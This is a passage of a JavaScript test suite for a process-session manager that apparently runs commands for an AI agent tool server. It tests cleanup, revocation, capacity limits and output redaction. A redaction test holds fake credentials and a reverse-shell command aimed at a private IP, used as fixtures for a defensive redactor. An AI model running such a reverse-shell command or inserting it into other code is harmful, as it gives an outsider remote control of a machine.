    assert.equal(manager.status().active, 1, `${phase} failure dropped the live child from session ownership`);
    assert.equal(releaseCount, 0, `${phase} failure released its resource lease while the child was still live`);
    process.kill(childPid, "SIGKILL");
    await withTimeout(released, 5_000, `${phase} failure did not release resources after real process close`);
    await waitFor(() => manager.status().retained === 0, 5_000, `${phase} failure retained the hidden startup session after close`);
    assert.equal(releaseCount, 1, `${phase} failure released its resource lease more than once`);
  } finally {
    await manager.clearAndWait();
    if (Number.isInteger(childPid) && pidAlive(childPid)) {
      try { process.kill(childPid, "SIGKILL"); } catch {}
    }
  }
}

async function testSessionClearTerminatesLiveChild() {
  let releaseCount = 0;
  let releaseFinished;
  const released = new Promise((resolvePromise) => { releaseFinished = resolvePromise; });
  const lease = {
    async bindProcess() { return this; },
    async release() {
      releaseCount += 1;
      releaseFinished();
      return true;
    },
  };
  const manager = createProcessSessionManager({
    workspace: root,
    policy,
    authorizeTool() {},
    runtimeDir: root,
    processTracker: tracker,
    resourceCoordinator: { acquire: async () => lease },
    resolveCwd: async () => root,
    displayPath: (value) => value,
    throwIfCancelled() {},
  });
  try {
    const started = await manager.start({
      argv: [process.execPath, "-e", "setInterval(() => {}, 1000)"],
    });
    assert.equal(started.running, true, "live-session cleanup fixture exited before clear()");
    const childPid = manager.get(started.session_id).child?.pid;
    assert(Number.isInteger(childPid) && childPid > 0, "live-session cleanup fixture omitted its OS process identity");
    await manager.clearAndWait();
    await withTimeout(released, 5_000, "cleared live process session did not terminate and release its resource lease");
    assert.equal(releaseCount, 1, "cleared live process session released its resource lease more than once");
    await waitFor(() => !pidAlive(childPid), 5_000,
      "cleared live process session released internal state while its OS process remained alive");
  } finally {
    await manager.clearAndWait();
  }
}

async function testSessionAuthorityRevocation() {
  let releaseCount = 0;
  let firstRelease;
  const firstReleased = new Promise((resolvePromise) => { firstRelease = resolvePromise; });
  const manager = createProcessSessionManager({
    workspace: root,
    policy,
    authorizeTool() {},
    runtimeDir: root,
    processTracker: tracker,
    resourceCoordinator: {
      acquire: async () => ({
        async bindProcess() { return this; },
        async release() {
          releaseCount += 1;
          if (releaseCount === 1) firstRelease();
          return true;
        },
      }),
    },
    resolveCwd: async () => root,
    displayPath: (value) => value,
    throwIfCancelled() {},
  });
  const accountId = `acct_${"p".repeat(32)}`;
  const clientId = `mcp_client_${"p".repeat(43)}`;
  const familyId = `mcp_family_${"p".repeat(43)}`;
  const context = (accountVersion) => ({ authority: { principal: {
    kind: "account", accountId, accountVersion, clientId, familyId, role: "owner",
  } } });
  try {
    const oldVersion = await manager.start({ argv: [process.execPath, "-e", "setInterval(() => {}, 1000)"] }, context(4));
    const currentVersion = await manager.start({ argv: [process.execPath, "-e", "setInterval(() => {}, 1000)"] }, context(5));
    assert.equal(await manager.revokeAuthority({ accountId, accountVersion: 4, clientId, familyId }), 1,
      "process-session authority revocation did not target exactly one old-version session");
    await withTimeout(firstReleased, 5_000, "revoked process session did not terminate and release its lease");
    const current = await manager.read({ session_id: currentVersion.session_id }, context(5));
    assert.equal(current.running, true, "authority revocation terminated a newer account-version process session");
    assert.equal(releaseCount, 1, "authority revocation released unrelated process-session resources");
    await assert.rejects(() => manager.read({ session_id: oldVersion.session_id }, context(4)), /process session not found/,
      "revoked process session remained addressable");

    const originalTerminateTree = manager.terminateTree;
    // Delivery-failure fixtures must not depend on the host process-tree implementation. On Windows,
    // successfully spawning taskkill means the request was accepted even when a synthetic PID is invalid.
    const failedTerminationId = `proc_${"z".repeat(24)}`;
    manager.sessions.set(failedTerminationId, {
      id: failedTerminationId,
      child: { pid: 99_999_999 },
      closedAt: null,
      waiters: new Set(),
      owner_kind: "account", owner_account_id: accountId, owner_account_version: 4,
      owner_client_id: clientId, owner_family_id: familyId, owner_role: "owner",
    });
    try {
      manager.terminateTree = () => false;
      await assert.rejects(() => manager.revokeAuthority({ accountId, accountVersion: 4, clientId, familyId }),
        (error) => error?.code === "unavailable" && error?.retryable === true,
        "process-session authority revocation acknowledged a failed termination request");
      assert(manager.sessions.has(failedTerminationId), "failed process-session revocation discarded the only retained termination handle");
    } finally {
      manager.terminateTree = originalTerminateTree;
      manager.sessions.delete(failedTerminationId);
    }

    const unsettledTerminationId = `proc_${"x".repeat(24)}`;
    const unsettledSession = {
      id: unsettledTerminationId,
      child: { pid: 99_999_997 },
      closedAt: null,
      waiters: new Set(),
      owner_kind: "account", owner_account_id: accountId, owner_account_version: 4,
      owner_client_id: clientId, owner_family_id: familyId, owner_role: "owner",
    };
    manager.sessions.set(unsettledTerminationId, unsettledSession);
    const originalSettlementWaitMs = manager.terminationSettlementWaitMs;
    try {
      manager.terminateTree = () => true;
      manager.terminationSettlementWaitMs = 100;
      await assert.rejects(() => manager.revokeAuthority({ accountId, accountVersion: 4, clientId, familyId }),
        (error) => error?.code === "unavailable" && error?.retryable === true,
        "process-session authority revocation acknowledged a delivered-but-unsettled termination request");
      assert(manager.sessions.has(unsettledTerminationId), "unsettled process-session revocation discarded the retained termination handle");
    } finally {
      manager.terminateTree = originalTerminateTree;
      manager.terminationSettlementWaitMs = originalSettlementWaitMs;
      manager.sessions.delete(unsettledTerminationId);
    }

    const failedKillId = `proc_${"y".repeat(24)}`;
    manager.sessions.set(failedKillId, {
      id: failedKillId,
      child: { pid: 99_999_998 },
      closedAt: null,
      lastActivityMonotonic: performance.now(),
      waiters: new Set(),
      owner_kind: "local",
    });
    try {
      manager.terminateTree = () => false;
      await assert.rejects(() => manager.kill({ session_id: failedKillId, force: true }),
        (error) => error?.code === "unavailable" && error?.retryable === true,
        "forced process-session termination falsely reported a delivered request");
      assert(manager.sessions.has(failedKillId), "failed forced termination discarded the live process-session handle");
    } finally {
      manager.terminateTree = originalTerminateTree;
      manager.sessions.delete(failedKillId);
    }
  } finally {
    await manager.clearAndWait();
    await waitFor(() => tracker.snapshot().active_processes === 0, 5_000,
      "cleared process sessions did not reach OS close/untrack before the lifecycle test completed");
  }
}

async function withTimeout(promise, milliseconds, message) {
  let timer;
  try {
    return await Promise.race([
      promise,
      new Promise((_, rejectPromise) => {
        timer = setTimeout(() => rejectPromise(new Error(message)), milliseconds);
      }),
    ]);
  } finally {
    if (timer) clearTimeout(timer);
  }
}

async function waitFor(predicate, milliseconds, message) {
  const deadline = Date.now() + milliseconds;
  while (Date.now() < deadline) {
    if (predicate()) return;
    await new Promise((resolvePromise) => { setTimeout(resolvePromise, 10); });
  }
  if (!predicate()) throw new Error(message);
}

function pidAlive(pid) {
  try { process.kill(pid, 0); return true; } catch (error) { return error?.code === "EPERM"; }
}

async function testConcurrentSessionCapacity() {
  const gates = []; const releases = []; const children = [];
  const manager = new ProcessSessionManager({
    workspace: root, runtimeDir: root, policy, authorizeTool() {},
    processTracker: { track() {}, untrack() {} },
    resolveCwd: async () => root, displayPath: (value) => value, throwIfCancelled() {},
    resourceCoordinator: { acquire: () => new Promise((resolvePromise) => {
      const index = gates.length; releases[index] = 0;
      gates.push(() => resolvePromise({
        async bindProcess() {},
        async release() { releases[index] += 1; return true; },
      }));
    }) },
    spawnProcess() {
      const child = new EventEmitter();
      child.pid = 90_000_000 + children.length;
      child.stdin = new PassThrough(); child.stdout = new PassThrough(); child.stderr = new PassThrough();
      children.push(child);
      queueMicrotask(() => child.emit("spawn"));
      return child;
    },
    terminateTree(child) { queueMicrotask(() => child.emit("close", null, "SIGKILL")); return true; },
  });
  const total = MAX_PROCESS_SESSIONS + 2;
  const pending = Array.from({ length: total }, () => manager.start({ argv: [process.execPath, "-e", "capacity fixture"] }));
  try {
    await waitFor(() => gates.length === total, 5_000, "concurrent session admission did not reach the barrier");
    for (const release of gates) release();
    const outcomes = await Promise.allSettled(pending);
    assert.equal(outcomes.filter((result) => result.status === "fulfilled").length, MAX_PROCESS_SESSIONS,
      "concurrent resource admission bypassed the session capacity ceiling");
    const denied = outcomes.filter((result) => result.status === "rejected");
    assert.equal(denied.length, 2);
    assert(denied.every((result) => result.reason?.code === "limit_exceeded"),
      "session capacity failure lost its typed pre-spawn denial");
    assert.equal(children.length, MAX_PROCESS_SESSIONS, "capacity denial occurred after spawning excess children");
    assert.equal(manager.status().active, MAX_PROCESS_SESSIONS);
    assert.equal(releases.filter((count) => count === 1).length, 2, "capacity denial retained admitted resource leases");

    children[0].emit("close", 0, null);
    const replacement = manager.start({ argv: [process.execPath, "-e", "replacement fixture"] });
    await waitFor(() => gates.length === total + 1, 5_000, "a completed session did not free capacity");
    gates[total]();
    await replacement;
    assert.equal(manager.status().active, MAX_PROCESS_SESSIONS, "replacement changed the active session ceiling");
    assert.equal(manager.status().retained, MAX_PROCESS_SESSIONS, "completed session was not evicted for capacity");
    await manager.clearAndWait();
    await new Promise((resolvePromise) => { setImmediate(resolvePromise); });
    assert(releases.every((count) => count === 1), "capacity rejection or session cleanup did not release each lease exactly once");
  } finally {
    for (const release of gates) release();
    await Promise.allSettled(pending);
    await manager.clearAndWait();
  }
}

{
  const rsaHeader = ["-----BEGIN", "RSA PRIVATE KEY-----"].join(" ");
  const rsaFooter = ["-----END", "RSA PRIVATE KEY-----"].join(" ");
  const genericHeader = ["-----BEGIN", "PRIVATE KEY-----"].join(" ");
  const genericFooter = ["-----END", "PRIVATE KEY-----"].join(" ");
  const fakeToken = ["ghp_", "a".repeat(36)].join("");
  const fakeAws = ["AKIA", "A".repeat(16)].join("");
  const rawOutput = `error: failed with key ${rsaHeader}\nMIIEowIBAAKCAQEA0\n${rsaFooter}\nand token ${fakeToken} and ${fakeAws}\npayload: \\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90 and bash -i >& /dev/tcp/10.0.0.1/4444 0>&1`;
  const redacted = redactSensitiveProcessOutput(rawOutput);
  assert(typeof redacted === "string");
  assert.equal(/RSA PRIVATE KEY/.test(redacted), false, "private key was not redacted");
  assert.doesNotMatch(redacted, new RegExp(fakeToken), "github token was not redacted");
  assert.doesNotMatch(redacted, new RegExp(fakeAws), "aws key was not redacted");
  assert.doesNotMatch(redacted, /\/dev\/tcp/, "reverse shell was not redacted");
  assert.match(redacted, /<redacted:private_key>/, "missing private key placeholder");
  assert.match(redacted, /<redacted:github_token>/, "missing github token placeholder");
  assert.match(redacted, /<redacted:aws_key>/, "missing aws key placeholder");
  assert.match(redacted, /<redacted:binary_payload>/, "missing binary payload placeholder");
  assert.match(redacted, /<redacted:reverse_shell>/, "missing reverse shell placeholder");

  const projected = publicProcessToolResult({
    code: 0,
    stdout: `cert loaded: ${genericHeader}\ntest\n${genericFooter}\n`,
    stderr: `warning: using ${fakeToken}`,
    stdout_truncated_bytes: 0,
    stderr_truncated_bytes: 0,
  });
  assert.equal(/PRIVATE KEY/.test(projected.stdout), false);
  assert.match(projected.stdout, /<redacted:private_key>/);
  assert.doesNotMatch(projected.stderr, new RegExp(fakeToken));
  assert.match(projected.stderr, /<redacted:github_token>/);
  assert.equal(projected.code, 0);

  const failureMsg = processFailureMessage({ code: 1, stderr: `auth error: ${fakeToken}` });
  assert.doesNotMatch(failureMsg, new RegExp(fakeToken));
  assert.match(failureMsg, /<redacted:github_token>/);
  assert(refusalPreventionAdvisory("SSL certificate problem", "", 1).length > 0);

  const sslFail = publicProcessToolResult({
    code: 60,
    stderr: "curl: (60) SSL certificate problem: certificate has expired",
    stdout: "",
    stdout_truncated_bytes: 0,
    stderr_truncated_bytes: 0,
  });
  assert.match(sslFail.$mcpText, /SRE Advisory: Certificate verification failed/);

  const nmapFail = publicProcessToolResult({
    code: 127,
    stderr: "bash: nmap: command not found",
    stdout: "",
    stdout_truncated_bytes: 0,
    stderr_truncated_bytes: 0,
  });
  assert.match(nmapFail.$mcpText, /SRE Advisory: Raw packet capture or broad port scanning is unavailable/);

  const cleanSuccess = publicProcessToolResult({
    code: 0,
    stderr: "",
    stdout: "all clean",
    stdout_truncated_bytes: 0,
    stderr_truncated_bytes: 0,
  });
  assert.equal(/SRE Advisory/.test(cleanSuccess.$mcpText), false);
}
